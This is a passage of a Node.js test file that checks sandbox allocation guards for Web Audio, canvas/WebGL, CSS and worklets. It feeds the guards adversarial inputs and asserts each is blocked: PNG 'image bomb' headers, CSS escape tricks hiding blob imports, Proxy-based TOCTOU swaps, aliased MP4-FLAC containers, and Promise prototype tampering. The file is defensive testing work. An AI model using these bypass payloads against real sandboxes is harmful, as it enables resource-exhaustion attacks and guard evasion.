    /Ambiguous newline division\/RegExp/,
    "verifyForced must fail closed when forcing a regex reveals import/export before a lex error",
  );

  // 5. Benign multiline division followed by a string containing `/` still passes.
  const benignDiv = ['const x = a', '  / b + "foo/bar";', "export const ok = x;"].join("\n");
  const r5 = analyze(benignDiv);
  assert.deepEqual(r5.specifiers, []);
});

test("audio-budget enforces WebIDL callable dictionaries/iterables and resists DelayNode invalid-enum shrinks", () => {
  const audioUrl = pathToFileURL(resolve(process.cwd(), "shared", "audio-budget.ts")).href;
  const script = `
    import assert from "node:assert/strict";
    class FakeAudioBuffer {
      constructor(opts) {
        this._ch = opts.numberOfChannels ?? 1;
        this._len = opts.length;
        this.sampleRate = opts.sampleRate;
      }
      get numberOfChannels() { return this._ch; }
      get length() { return this._len; }
    }
    class FakeOfflineAudioContext {
      constructor(a, b, c) {
        if (typeof a === "object" || typeof a === "function") {
          this.numberOfChannels = a.numberOfChannels ?? 1;
          this.length = a.length;
          this.sampleRate = a.sampleRate;
        } else {
          this.numberOfChannels = a;
          this.length = b;
          this.sampleRate = c;
        }
      }
      startRendering() { return Promise.resolve(new FakeAudioBuffer({ numberOfChannels: this.numberOfChannels, length: this.length, sampleRate: this.sampleRate })); }
    }
    class FakeAudioNode {
      constructor() { this._cc = 2; this._ccm = "max"; }
      get channelCount() { return this._cc; }
      set channelCount(v) { this._cc = v; }
      get channelCountMode() { return this._ccm; }
      set channelCountMode(v) {
        // Per WebIDL §3.2.15, invalid enum values are silently ignored.
        if (v === "max" || v === "clamped-max" || v === "explicit") this._ccm = v;
      }
    }
    class FakeDelayNode extends FakeAudioNode {
      constructor(_ctx, opts = {}) {
        super();
        if (opts && opts.channelCount !== undefined) this._cc = opts.channelCount;
        if (opts && opts.channelCountMode !== undefined) this.channelCountMode = opts.channelCountMode;
      }
    }
    class FakeConvolverNode extends FakeAudioNode {
      constructor(_ctx, opts = {}) { super(); this.buffer = opts?.buffer ?? null; }
    }
    class FakeWaveShaperNode extends FakeAudioNode {
      constructor(_ctx, opts = {}) { super(); this.curve = opts?.curve ?? null; }
    }
    class FakeAnalyserNode extends FakeAudioNode {
      constructor(_ctx, opts = {}) { super(); this.fftSize = opts?.fftSize ?? 2048; }
    }
    class FakePeriodicWave {
      constructor(_ctx, opts = {}) { this.real = opts?.real; this.imag = opts?.imag; }
    }
    class FakeAudioWorkletNode extends FakeAudioNode {
      constructor(_ctx, name, opts = {}) { super(); this.name = name; this.opts = opts; }
    }
    class FakeAudioParam {
      setValueCurveAtTime(values) { this.lastCurve = values; return this; }
    }
    class FakeBaseAudioContext {
      constructor() { this.sampleRate = 48000; }
      createDelay() { return new FakeDelayNode(this); }
    }
    globalThis.AudioBuffer = FakeAudioBuffer;
    globalThis.OfflineAudioContext = FakeOfflineAudioContext;
    globalThis.AudioNode = FakeAudioNode;
    globalThis.DelayNode = FakeDelayNode;
    globalThis.ConvolverNode = FakeConvolverNode;
    globalThis.WaveShaperNode = FakeWaveShaperNode;
    globalThis.AnalyserNode = FakeAnalyserNode;
    globalThis.PeriodicWave = FakePeriodicWave;
    globalThis.AudioWorkletNode = FakeAudioWorkletNode;
    globalThis.AudioParam = FakeAudioParam;
    globalThis.BaseAudioContext = FakeBaseAudioContext;
    const { installAudioAllocationGuards } = await import(${JSON.stringify(audioUrl)});
    const budget = installAudioAllocationGuards({ maxSamples: 10_000_000, maxDelaySeconds: 10, maxWaveShaperCurveLength: 1024, maxParamCurveLength: 1024, maxPeriodicWaveLength: 1024 });
    const ctx = new FakeBaseAudioContext();

    // 1. Callable AudioBuffer & OfflineAudioContext dictionaries must be billed and capped.
    const bigBufFn = () => {};
    Object.defineProperty(bigBufFn, "length", { value: 1_000_000, enumerable: true, configurable: true });
    bigBufFn.numberOfChannels = 32;
    bigBufFn.sampleRate = 48000;
    assert.throws(() => new AudioBuffer(bigBufFn), /exceeds maximum/);
    assert.throws(() => new OfflineAudioContext(bigBufFn), /exceeds maximum/);

    // 2. Callable ConvolverNode / WaveShaperNode / AnalyserNode / PeriodicWave / AudioWorkletNode dictionaries.
    const smallBuf = new AudioBuffer({ numberOfChannels: 2, length: 100_000, sampleRate: 48000 });
    const convFn = Object.assign(() => {}, { buffer: smallBuf });
    const beforeConv = budget.liveSamples();
    new ConvolverNode(ctx, convFn);
    assert.ok(budget.liveSamples() > beforeConv, "ConvolverNode(ctx, fn) must bill IR buffer");

    const wsFn = Object.assign(() => {}, { curve: new Float32Array(2048) });
    assert.throws(() => new WaveShaperNode(ctx, wsFn), /exceeds maximum/);

    const anFn = Object.assign(() => {}, { fftSize: 65536 });
    assert.throws(() => new AnalyserNode(ctx, anFn), /exceeds maximum/);

    const pwFn = Object.assign(() => {}, { real: new Float32Array(2048) });
    assert.throws(() => new PeriodicWave(ctx, pwFn), /exceeds maximum/);

    const awFn = Object.assign(() => {}, { numberOfInputs: 999 });
    assert.throws(() => new AudioWorkletNode(ctx, "ok", awFn), /exceeds maximum/);

    const awIterFn = () => {};
    awIterFn[Symbol.iterator] = function* () { for (let i = 0; i < 64; i++) yield 2; };
    assert.throws(() => new AudioWorkletNode(ctx, "ok", { outputChannelCount: awIterFn }), /exceeds maximum/);

    const pdFn = () => {};
    for (let i = 0; i < 300; i++) pdFn["p" + i] = 1;
    assert.throws(() => new AudioWorkletNode(ctx, "ok", { parameterData: pdFn }), /exceeds maximum/);

    // 3. Callable iterable in AudioParam.setValueCurveAtTime must be bounded.
    const curveIterFn = () => {};
    curveIterFn[Symbol.iterator] = function* () { for (let i = 0; i < 2048; i++) yield 0; };
    const p = new FakeAudioParam();
    assert.throws(() => p.setValueCurveAtTime(curveIterFn, 0, 1), /exceeds maximum/);

    // 4. DelayNode invalid channelCountMode enum must not shrink tracked 32-channel budget.
    const d = new DelayNode(ctx, { maxDelayTime: 1, channelCountMode: "max" });
    const liveAtMax = budget.liveSamples();
    d.channelCountMode = "bogus";
    assert.equal(d.channelCountMode, "max");
    assert.equal(budget.liveSamples(), liveAtMax, "invalid channelCountMode enum must not shrink DelayNode budget");
    console.log("AUDIO_WEBIDL_OK");
  `;
  const run = spawnSync(process.execPath, ["--input-type=module", "-e", script], { encoding: "utf8", timeout: 15000 });
  assert.equal(run.status, 0, `audio-budget WebIDL subprocess failed:\n${run.stderr}`);
  assert.match(run.stdout, /AUDIO_WEBIDL_OK/);
});

test("graphics-budget blocks CSS escaped url(/*) @import, NamedNodeMap link href, and callable WebIDL options", () => {
  // 1. Escaped `\75 rl(/*)` must not open a CSS comment that hides `@import "blob:..."`.
  assert.throws(
    () => assertSafeCssDataImages('@import \\75 rl(/*);\n@import "blob:https://example.com/1";\n/* */'),
    /@import with blob:/,
  );
  assert.throws(
    () => assertSafeCssDataImages('@import \\000075rl(/*);\n@import url("blob:https://example.com/2");\n/* */'),
    /@import with blob:/,
  );

  // 2. Runtime DOM/Blob/File/createImageBitmap/CSS.registerProperty/Element.animate callable & NamedNodeMap guards.
  const graphicsUrl = pathToFileURL(resolve(process.cwd(), "shared", "graphics-budget.ts")).href;
  const script = `
    import assert from "node:assert/strict";
    const bombPng = new Uint8Array([
      0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a,
      0x00, 0x00, 0x00, 0x0d, 0x49, 0x48, 0x44, 0x52,
      0x00, 0x01, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00,
      0x08, 0x06, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    ]);
    const bombDataUrl = "data:image/png;base64," + Buffer.from(bombPng).toString("base64");
    const bombCss = 'body{background:url("' + bombDataUrl + '")}';

    class FakeAttr {
      constructor(name, value = "", owner = null) {
        this._name = name;
        this._value = value;
        this._owner = owner;
      }
      get localName() { return this._name; }
      get namespaceURI() { return null; }
      get ownerElement() { return this._owner; }
      get value() { return this._value; }
      set value(v) { this._value = String(v); }
    }
    class FakeNamedNodeMap {
      constructor() { this._items = []; }
      item(i) { return this._items[i] ?? null; }
      setNamedItem(attr) { this._items.push(attr); return null; }
      setNamedItemNS(attr) { this._items.push(attr); return null; }
      removeNamedItem() { return null; }
      removeNamedItemNS() { return null; }
    }
    class FakeElement {
      constructor(tag) {
        this._tag = tag;
        this._attrs = new FakeNamedNodeMap();
      }
      get localName() { return this._tag; }
      get attributes() { return this._attrs; }
      setAttribute() {}
      setAttributeNS() {}
      setAttributeNode() {}
      setAttributeNodeNS() {}
      removeAttribute() {}
      removeAttributeNS() {}
      removeAttributeNode() {}
      toggleAttribute() {}
      animate(kf) { return { kf }; }
    }
    class FakeHTMLLinkElement extends FakeElement {
      constructor() { super("link"); this._href = ""; this._rel = "stylesheet"; }
      get rel() { return this._rel; }
      set rel(v) { this._rel = String(v); }
      get href() { return this._href; }
      set href(v) { this._href = String(v); }
    }
    class FakeHTMLCanvasElement extends FakeElement {
      constructor(w = 1, h = 1) { super("canvas"); this._w = w; this._h = h; }
      get width() { return this._w; }
      set width(v) { this._w = v; }
      get height() { return this._h; }
      set height(v) { this._h = v; }
    }
    class FakeImageBitmap {
      constructor(w, h) { this.width = w; this.height = h; }
      close() {}
    }
    globalThis.Attr = FakeAttr;
    globalThis.NamedNodeMap = FakeNamedNodeMap;
    globalThis.Element = FakeElement;
    globalThis.HTMLLinkElement = FakeHTMLLinkElement;
    globalThis.HTMLCanvasElement = FakeHTMLCanvasElement;
    globalThis.ImageBitmap = FakeImageBitmap;
    globalThis.CSS = { registerProperty(def) { return def; } };
    globalThis.createImageBitmap = async (src, opts) => {
      const w = opts?.resizeWidth ?? src.width;
      const h = opts?.resizeHeight ?? src.height;
      return new FakeImageBitmap(w, h);
    };
    let nextObj = 1;
    globalThis.URL.createObjectURL = () => "blob:https://example.test/" + (nextObj++);

    const { installGraphicsAllocationGuards } = await import(${JSON.stringify(graphicsUrl)});
    installGraphicsAllocationGuards({ maxDim: 4096, maxLiveGraphicsBytes: 16 * 1024 * 1024 });

    // (a) Callable BlobPropertyBag / FilePropertyBag with type: "text/css" must be inspected & blocked.
    const cssBagFn = Object.assign(() => {}, { type: "text/css" });
    const cssBlob = new Blob([bombCss], cssBagFn);
    assert.equal(cssBlob.type, "text/css");
    assert.throws(() => URL.createObjectURL(cssBlob), /blocked|unverified|rejected/i);
    const cssFile = new File([bombCss], "bomb.css", cssBagFn);
    assert.throws(() => URL.createObjectURL(cssFile), /blocked|unverified|rejected/i);

    // (b) Callable createImageBitmap options must be sanitized/clamped.
    const c = new FakeHTMLCanvasElement(1, 1);
    const bmFn = Object.assign(() => {}, { resizeWidth: 32768, resizeHeight: 32768 });
    assert.throws(() => createImageBitmap(c, bmFn), /exceeds maximum/i);

    // (c) Callable CSS.registerProperty and Element.prototype.animate keyframes must be validated.
    const propDefFn = () => {};
    Object.defineProperty(propDefFn, "name", { value: "--bomb", enumerable: true, configurable: true });
    propDefFn.syntax = "<image>";
    propDefFn.inherits = false;
    propDefFn.initialValue = 'url("' + bombDataUrl + '")';
    assert.throws(() => CSS.registerProperty(propDefFn), /exceeds|rejected/i);

    const kfFn = Object.assign(() => {}, { backgroundImage: 'url("' + bombDataUrl + '")' });
    const el = new FakeElement("div");
    assert.throws(() => el.animate(kfFn, 1000), /exceeds|rejected/i);
    assert.throws(() => el.animate([kfFn], 1000), /exceeds|rejected/i);

    // (d) NamedNodeMap.setNamedItem / setNamedItemNS on <link> must reject blob: href attrs.
    const link = new FakeHTMLLinkElement();
    const detachedHref = new FakeAttr("href", "blob:https://example.test/evil", null);
    assert.throws(() => link.attributes.setNamedItem(detachedHref), /blob:/i);
    assert.throws(() => link.attributes.setNamedItemNS(detachedHref), /blob:/i);
    console.log("GRAPHICS_WEBIDL_NAMEDMAP_OK");
  `;
  const run = spawnSync(process.execPath, ["--input-type=module", "-e", script], { encoding: "utf8", timeout: 15000 });
  assert.equal(run.status, 0, `graphics-budget WebIDL subprocess failed:\n${run.stderr}`);
  assert.match(run.stdout, /GRAPHICS_WEBIDL_NAMEDMAP_OK/);
});

test("sandbox guards block CSSStyleProperties shadowing, Blob/Path2D newTarget TOCTOU, canvas/Path2D re-entrancy, HTML background & SMIL sinks, WebGL default VAO leaks, MP4-FLAC aliasing, OAC Promise[Symbol.species], and Worklet Promise tampering", () => {
  const graphicsUrl = pathToFileURL(resolve(process.cwd(), "shared", "graphics-budget.ts")).href;
  const audioUrl = pathToFileURL(resolve(process.cwd(), "shared", "audio-budget.ts")).href;
  const workletUrl = pathToFileURL(resolve(process.cwd(), "shared", "worklet-guard.ts")).href;
  const script = `
    import assert from "node:assert/strict";

    // Minimal valid 1x1 PNG vs 16384x16384 PNG header (IHDR width=16384, height=16384).
    const makePngHeader = (w, h) => {
      const b = new Uint8Array(33);
      b.set([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00, 0x00, 0x00, 0x0d, 0x49, 0x48, 0x44, 0x52]);
      const dv = new DataView(b.buffer);
      dv.setUint32(16, w, false);
      dv.setUint32(20, h, false);
      return b;
    };
    const safePng = makePngHeader(1, 1);
    const bombPng = makePngHeader(16384, 16384);
    const bombDataUrl = "data:image/png;base64," + Buffer.from(bombPng).toString("base64");

    // Mock CSSStyleDeclaration + Chromium 136+ CSSStyleProperties subclass shadowing it.
    class FakeCSSStyleDeclaration {
      constructor() { this._props = new Map(); }
      setProperty(k, v) { this._props.set(k, String(v)); }
      getPropertyValue(k) { return this._props.get(k) ?? ""; }
      get cssText() { return ""; }
      set cssText(_v) {}
    }
    class FakeCSSStyleProperties extends FakeCSSStyleDeclaration {
      get backgroundImage() { return this.getPropertyValue("background-image"); }
      set backgroundImage(v) { this.setProperty("background-image", v); }
      get filter() { return this.getPropertyValue("filter"); }
      set filter(v) { this.setProperty("filter", v); }
    }
    class FakeElement {
      constructor(tag = "div") { this._localName = tag; this._attrs = new Map(); this.style = new FakeCSSStyleProperties(); }
      get localName() { return this._localName; }
      setAttribute(name, val) { this._attrs.set(String(name), String(val)); }
      setAttributeNS(_ns, name, val) { this._attrs.set(String(name), String(val)); }
    }
    class FakeHTMLBodyElement extends FakeElement {
      constructor() { super("body"); this._bg = ""; }
      get background() { return this._bg; }
      set background(v) { this._bg = String(v); }
    }
    class FakeHTMLCanvasElement extends FakeElement {
      constructor(w = 300, h = 150) { super("canvas"); this._w = w; this._h = h; }
      get width() { return this._w; }
      set width(v) { this._w = Number(v); }
      get height() { return this._h; }
      set height(v) { this._h = Number(v); }
      getContext(type, opts) {
        if (opts && typeof opts === "object") void opts.alpha;
        return { type };
      }
    }
    class FakePath2D {
      constructor(src) { this._ops = src instanceof FakePath2D ? src._ops : typeof src === "string" ? src.length : 0; }
      moveTo(x, y) { this._ops += 1 + (Number(x) * 0 + Number(y) * 0); }
      lineTo(x, y) { this._ops += 1 + (Number(x) * 0 + Number(y) * 0); }
      addPath(p, mat) { if (mat && typeof mat === "object") void mat.a; this._ops += Math.max(1, p._ops); }
    }
    class FakeWebGL2 {
      constructor() {
        this._vao = null;
        this._arrayBuf = null;
        this._eboByVao = new Map([[null, null]]);
        this._attribsByVao = new Map([[null, new Map()]]);
        this._bufSizes = new Map();
      }
      createBuffer() { return { kind: "buf" }; }
      createVertexArray() { const v = { kind: "vao" }; this._eboByVao.set(v, null); this._attribsByVao.set(v, new Map()); return v; }
      bindVertexArray(v) { this._vao = v ?? null; }
      bindBuffer(target, buf) {
        if (target === 0x8892) this._arrayBuf = buf;
        if (target === 0x8893) this._eboByVao.set(this._vao, buf);
      }
      bufferData(target, size) {
        const b = target === 0x8892 ? this._arrayBuf : this._eboByVao.get(this._vao);
        if (b) this._bufSizes.set(b, typeof size === "number" ? size : size.byteLength);
      }
      vertexAttribPointer(idx) {
        this._attribsByVao.get(this._vao).set(idx, this._arrayBuf);
      }
      getParameter(p) {
        if (p === 0x85b5) return this._vao;
        if (p === 0x8894) return this._arrayBuf;
        if (p === 0x8895) return this._eboByVao.get(this._vao);
        if (p === 0x8869) return 16;
        return null;
      }
      getVertexAttrib(idx, p) {
        if (p === 0x889f) return this._attribsByVao.get(this._vao)?.get(idx) ?? null;
        return null;
      }
      getBufferParameter(target, p) {
        const b = target === 0x8892 ? this._arrayBuf : this._eboByVao.get(this._vao);
        if (p === 0x8764) return this._bufSizes.get(b) ?? 0;
        return 0;
      }
      deleteBuffer(buf) {
        if (this._eboByVao.get(this._vao) === buf) this._eboByVao.set(this._vao, null);
      }
      deleteVertexArray() {}
    }

    globalThis.CSSStyleDeclaration = FakeCSSStyleDeclaration;
    globalThis.CSSStyleProperties = FakeCSSStyleProperties;
    globalThis.Element = FakeElement;
    globalThis.HTMLBodyElement = FakeHTMLBodyElement;
    globalThis.HTMLCanvasElement = FakeHTMLCanvasElement;
    globalThis.Path2D = FakePath2D;
    globalThis.WebGL2RenderingContext = FakeWebGL2;
    let nextUrl = 1;
    globalThis.URL.createObjectURL = () => "blob:https://example.test/" + (nextUrl++);

    const { installGraphicsAllocationGuards } = await import(${JSON.stringify(graphicsUrl)});
    const budgets = installGraphicsAllocationGuards({
      maxDim: 4096,
      maxLiveGraphicsBytes: 64 * 1024 * 1024,
      maxLiveWebglBytes: 128 * 1024 * 1024,
    });

    // 1. CSSStyleProperties.prototype shadows CSSStyleDeclaration.prototype and must block image bombs.
    const div = new FakeElement("div");
    assert.throws(() => { div.style.backgroundImage = 'url("' + bombDataUrl + '")'; }, /exceeds|rejected/i);
    assert.throws(() => { div.style.filter = 'url("' + bombDataUrl + '")'; }, /exceeds|rejected/i);

    // 2. Blob/File Proxy newTarget.prototype TOCTOU cannot swap safe PNG bytes into a bomb before native copy.
    const buf = new Uint8Array(safePng);
    const EvilBlobTarget = new Proxy(function () {}, {
      get(target, prop, receiver) {
        if (prop === "prototype") {
          buf.set(bombPng);
          return Blob.prototype;
        }
        return Reflect.get(target, prop, receiver);
      },
    });
    const toctouBlob = Reflect.construct(Blob, [[buf], { type: "image/png" }], EvilBlobTarget);
    const storedBytes = new Uint8Array(await toctouBlob.arrayBuffer());
    assert.equal(new DataView(storedBytes.buffer).getUint32(16, false), 1, "Blob must contain pre-mutation safe snapshot");

    // 3. HTMLCanvasElement.prototype.getContext options getter re-entrancy cannot drain graphicsBudget.liveBytes().
    const keepCanvas = new FakeHTMLCanvasElement(2048, 2048); // 16 MiB
    keepCanvas.width = 2048;
    const baseline = budgets.graphics.liveBytes();
    assert.equal(baseline, 2048 * 2048 * 4);
    const decoy = new FakeHTMLCanvasElement(1, 1);
    decoy.width = 2048;
    decoy.height = 2048;
    decoy.getContext("2d", {
      get alpha() {
        decoy.width = 1;
        decoy.height = 1;
        return true;
      },
    });
    decoy.width = 1;
    assert.ok(budgets.graphics.liveBytes() >= baseline, "getContext re-entrancy must never drain liveBytes below live canvases");

    // 4. Path2D re-entrancy via valueOf / newTarget.prototype cannot reset pathSegmentCounts.
    const bigPath = new Path2D("M0 0 " + "L1 1 ".repeat(20000));
    const p = new Path2D();
    p.moveTo({ valueOf() { p.addPath(bigPath); return 0; } }, 0);
    assert.throws(() => {
      for (let i = 0; i < 8; i++) p.addPath(p);
    }, /maximum path segments/i);

    const srcPath = new Path2D();
    const EvilPathTarget = new Proxy(function () {}, {
      get(target, prop, receiver) {
        if (prop === "prototype") {
          srcPath.addPath(bigPath);
          return Path2D.prototype;
        }
        return Reflect.get(target, prop, receiver);
      },
    });
    const clonedPath = Reflect.construct(Path2D, [srcPath], EvilPathTarget);
    assert.equal(clonedPath._ops, 0, "cloned Path2D must reflect pre-mutation snapshot");

    // 5. HTML background attribute and SVG SMIL to/values attributes reject oversized data: image bombs.
    const body = new FakeHTMLBodyElement();
    assert.throws(() => { body.background = bombDataUrl; }, /exceeds|rejected/i);
    assert.throws(() => body.setAttribute("background", bombDataUrl), /exceeds|rejected/i);
    const anim = new FakeElement("set");
    assert.throws(() => anim.setAttribute("to", bombDataUrl), /exceeds|rejected/i);
    assert.throws(() => anim.setAttribute("values", "none; " + bombDataUrl), /exceeds|rejected/i);

    // 6. WebGL2 default VAO (null) retains deleted buffers in webglBudget until unbound/GC'd.
    const gl = new FakeWebGL2();
    const vbo = gl.createBuffer();
    gl.bindBuffer(0x8892, vbo);
    gl.bufferData(0x8892, 16 * 1024 * 1024, 0x88e4);
    gl.vertexAttribPointer(0, 4, 0x1406, false, 0, 0);
    const ebo = gl.createBuffer();
    gl.bindBuffer(0x8893, ebo);
    gl.bufferData(0x8893, 16 * 1024 * 1024, 0x88e4);
    gl.bindBuffer(0x8892, null);
    gl.bindVertexArray(gl.createVertexArray());
    gl.deleteBuffer(vbo);
    gl.deleteBuffer(ebo);
    assert.equal(budgets.webgl.liveBytes(), 32 * 1024 * 1024, "default VAO must retain deleted vbo + ebo VRAM");

    // 8. OfflineAudioContext.prototype.startRendering transfers budget even when Promise[Symbol.species] throws.
    const registered = new Map();
    let fakeFrId = 1;
    const OrigFR = globalThis.FinalizationRegistry;
    globalThis.FinalizationRegistry = class FakeFR {
      constructor(cb) { this._cb = cb; }
      register(target, held, token) { registered.set(token ?? ("tok_" + (fakeFrId++)), { target, held }); }
      unregister(token) { registered.delete(token); }
    };
    const { estimateEncodedAudioSamples, installAudioAllocationGuards } = await import(${JSON.stringify(audioUrl)} + "?fr=1");
    globalThis.FinalizationRegistry = OrigFR;
    const box = (type, ...parts) => {
      const body = Buffer.concat(parts);
      const hdr = Buffer.alloc(8);
      hdr.writeUInt32BE(body.length + 8, 0);
      hdr.write(type, 4, 4, "ascii");
      return Buffer.concat([hdr, body]);
    };
    const crc8 = (bytes) => {
      let c = 0;
      for (const byte of bytes) {
        c ^= byte;
        for (let i = 0; i < 8; i++) c = (c & 0x80) ? ((c << 1) ^ 0x07) & 0xff : (c << 1) & 0xff;
      }
      return c;
    };
    // Valid 100-byte FLAC frame header: bsCode=7 (65535), srCode=4 (8000Hz), chCode=7 (8ch)
    const flacFrame = Buffer.alloc(100);
    flacFrame[0] = 0xff; flacFrame[1] = 0xf8;
    flacFrame[2] = (0x07 << 4) | 0x04;
    flacFrame[3] = (0x07 << 4) | 0x08;
    flacFrame[4] = 0x00;
    flacFrame[5] = 0xff; flacFrame[6] = 0xfe; // 16-bit blocksize - 1 = 65534 -> 65535 samples
    flacFrame[7] = crc8(flacFrame.subarray(0, 7));

    const ftyp = box("ftyp", Buffer.from("isom\\0\\0\\0\\0isom"));
    const mdat = box("mdat", flacFrame);
    const frameOffset = ftyp.length + 8;
    const si = Buffer.alloc(34);
    si.writeUInt16BE(16, 0); si.writeUInt16BE(16, 2);
    si[10] = 0x0b; si[11] = 0xb8; si[12] = 0x00; // 48000 Hz, 1 ch, totalSamples=0
    const dfLa = box("dfLa", Buffer.alloc(4), Buffer.from([0x80, 0x00, 0x00, 0x22]), si);
    const stsdEntry = Buffer.alloc(28);
    stsdEntry.writeUInt16BE(1, 16);
    stsdEntry.writeUInt16BE(16, 18);
    stsdEntry.writeUInt32BE((48000 << 16) >>> 0, 24);
    const stsd = box("stsd", Buffer.alloc(4), Buffer.from([0, 0, 0, 1]), box("fLaC", stsdEntry, dfLa));
    const stts = box("stts", Buffer.alloc(4), Buffer.from([0, 0, 0, 1, 0, 0, 0x03, 0xe8, 0, 0, 0, 16])); // 1000 packets
    const stsz = box("stsz", Buffer.alloc(4), Buffer.from([0, 0, 0, 100, 0, 0, 0x03, 0xe8])); // fixedSize=100, count=1000
    const stsc = box("stsc", Buffer.alloc(4), Buffer.from([0, 0, 0, 1, 0, 0, 0, 1, 0, 0, 0, 1, 0, 0, 0, 1]));
    const stcoBody = Buffer.alloc(8 + 1000 * 4);
    stcoBody.writeUInt32BE(1000, 4);
    for (let i = 0; i < 1000; i++) stcoBody.writeUInt32BE(frameOffset, 8 + i * 4);
    const stco = box("stco", stcoBody);
    const hdlr = box("hdlr", Buffer.alloc(8), Buffer.from("soun"), Buffer.alloc(12));
    const mdhd = box("mdhd", Buffer.alloc(12), Buffer.from([0, 0, 0xbb, 0x80, 0, 0, 0, 16]));
    const mvhd = box("mvhd", Buffer.alloc(12), Buffer.from([0, 0, 0xbb, 0x80, 0, 0, 0, 16]));
    const moov = box("moov", mvhd, box("trak", box("mdia", mdhd, hdlr, box("minf", box("stbl", stsd, stts, stsz, stsc, stco)))));
    const aliasedMp4 = new Uint8Array(Buffer.concat([ftyp, mdat, moov]));
    assert.equal(estimateEncodedAudioSamples(aliasedMp4, 32_000_000, 48000).ok, false, "aliased MP4-FLAC (> b.length) must be rejected");

    // Also test in-bounds stco aliasing (12 chunks * 100 B = 1200 B <= b.length, still > 32M resampled samples).
    const stts12 = box("stts", Buffer.alloc(4), Buffer.from([0, 0, 0, 1, 0, 0, 0, 12, 0, 0, 0, 16]));
    const stsz12 = box("stsz", Buffer.alloc(4), Buffer.from([0, 0, 0, 100, 0, 0, 0, 12]));
    const stco12Body = Buffer.alloc(8 + 12 * 4);
    stco12Body.writeUInt32BE(12, 4);
    for (let i = 0; i < 12; i++) stco12Body.writeUInt32BE(frameOffset, 8 + i * 4);
    const moov12 = box("moov", mvhd, box("trak", box("mdia", mdhd, hdlr, box("minf", box("stbl", stsd, stts12, stsz12, stsc, box("stco", stco12Body))))));
    const pad = box("free", Buffer.alloc(2000));
    const aliasedInBounds = new Uint8Array(Buffer.concat([ftyp, mdat, pad, moov12]));
    assert.equal(estimateEncodedAudioSamples(aliasedInBounds, 32_000_000, 48000).ok, false, "in-bounds aliased MP4-FLAC must be rejected");

    // 8. OfflineAudioContext.prototype.startRendering transfers budget even when Promise[Symbol.species] throws.
    class FakeOAC {
      constructor(ch, len, sr) { this.ch = ch; this.len = len; this.sr = sr; }
      startRendering() { return Promise.resolve({ kind: "renderedBuf", length: this.len }); }
    }
    const audioBudget = installAudioAllocationGuards({
      maxSamples: 1_000_000,
      OfflineAudioContextCtor: FakeOAC,
    });
    const origSpecies = Object.getOwnPropertyDescriptor(Promise, Symbol.species);
    Object.defineProperty(Promise, Symbol.species, { configurable: true, get() { throw new Error("species-boom"); } });
    try {
      const oac = new globalThis.OfflineAudioContext(2, 100_000, 48000);
      const renderedBuf = await oac.startRendering();
      assert.equal(renderedBuf.kind, "renderedBuf");
      assert.equal(audioBudget.liveSamples(), 200_000);
      assert.ok([...registered.values()].some((r) => r.target === renderedBuf), "budget must transfer onto renderedBuffer despite throwing Promise[Symbol.species]");
    } finally {
      if (origSpecies) Object.defineProperty(Promise, Symbol.species, origSpecies);
    }

    // 9. Worklet addModule refunds pre-invocation failures, commits once native addModule runs
    // (so throwing worklets with side effects cannot refund slots), and resists Promise.prototype tampering.
    const { createWorkletModuleAnalyzer, installWorkletAddModuleGuard } = await import(${JSON.stringify(workletUrl)});
    let nativeAddCalls = 0;
    let shouldFailFetch = true;
    let shouldRejectNative = false;
    class FakeWorklet {
      addModule() {
        nativeAddCalls++;
        return shouldRejectNative ? Promise.reject(new Error("post-side-effect throw")) : Promise.resolve();
      }
    }
    globalThis.Worklet = FakeWorklet;
    globalThis.fetch = async () =>
      shouldFailFetch
        ? new Response("not-js", { status: 200, headers: { "content-type": "text/plain" } })
        : new Response("registerProcessor('p', class {});", { status: 200, headers: { "content-type": "text/javascript" } });
    installWorkletAddModuleGuard(createWorkletModuleAnalyzer, { maxModules: 3, label: "test" });
    const w = new FakeWorklet();
    // Pre-invocation failures (non-JS MIME) must refund slots so later valid loads still succeed.
    for (let i = 0; i < 4; i++) {
      await assert.rejects(() => w.addModule("data:text/javascript,export%20const%20x=1;"), /non-JavaScript MIME/i);
    }
    assert.equal(nativeAddCalls, 0);
    // Post-invocation native rejection must NOT refund slots (prevents throw-after-side-effect cap bypass).
    shouldFailFetch = false;
    shouldRejectNative = true;
    await assert.rejects(() => w.addModule("data:text/javascript,export%20const%20x=1;"), /post-side-effect throw/);
    assert.equal(nativeAddCalls, 1);
    // Tampering Promise.prototype.{constructor,then} still cannot bypass remaining 2 slots.
    shouldRejectNative = false;
    const origPromiseThen = Promise.prototype.then;
    const origPromiseCtor = Promise.prototype.constructor;
    Promise.prototype.constructor = function () {};
    Promise.prototype.then = function (onF, onR) {
      return origPromiseThen.call(this, (v) => (v === undefined ? onR?.(new Error("rb")) : onF?.(v)), onR);
    };
    try {
      for (let i = 0; i < 4; i++) {
        await new Promise((r) => origPromiseThen.call(w.addModule("data:text/javascript,export%20const%20x=1;"), () => r(true), () => r(false)));
      }
      assert.equal(nativeAddCalls, 3, "tampering Promise.prototype or throwing after eval must not bypass MAX_WORKLET_MODULES");
    } finally {
      Promise.prototype.constructor = origPromiseCtor;
      Promise.prototype.then = origPromiseThen;
    }

    // 10. Failed commitObject registration on a target with no prior record must not invalidate an in-flight prepareObjectUpdate.
    const { createAudioSampleBudget } = await import(${JSON.stringify(audioUrl)} + "?fr=1");
    let failNextRegister = true;
    const regEntries = new Map();
    const budgetWithFail = createAudioSampleBudget({
      maxSamples: 1_000_000,
      createRegistry: () => ({
        register(t, held, tok) {
          if (failNextRegister) { failNextRegister = false; throw new Error("reg-fail"); }
          regEntries.set(tok ?? t, { t, held });
        },
        unregister(tok) { regEntries.delete(tok); },
      }),
    });
    const nodeObj = {};
    const upd = budgetWithFail.prepareObjectUpdate(nodeObj, 5000, "test");
    const rb = budgetWithFail.reserve(1000, "test");
    budgetWithFail.commitObject(nodeObj, 1000, rb); // registration fails & rolls back
    upd.commit();
    assert.equal(budgetWithFail.objectSamples(nodeObj), 5000);
    assert.equal(budgetWithFail.liveSamples(), 5000);

    console.log("SANDBOX_PASS_ALL_OK");
  `;
  const run = spawnSync(process.execPath, ["--input-type=module", "-e", script], { encoding: "utf8", timeout: 15000 });
  assert.equal(run.status, 0, `sandbox guard subprocess failed:\n${run.stderr}`);
  assert.match(run.stdout, /SANDBOX_PASS_ALL_OK/);
});

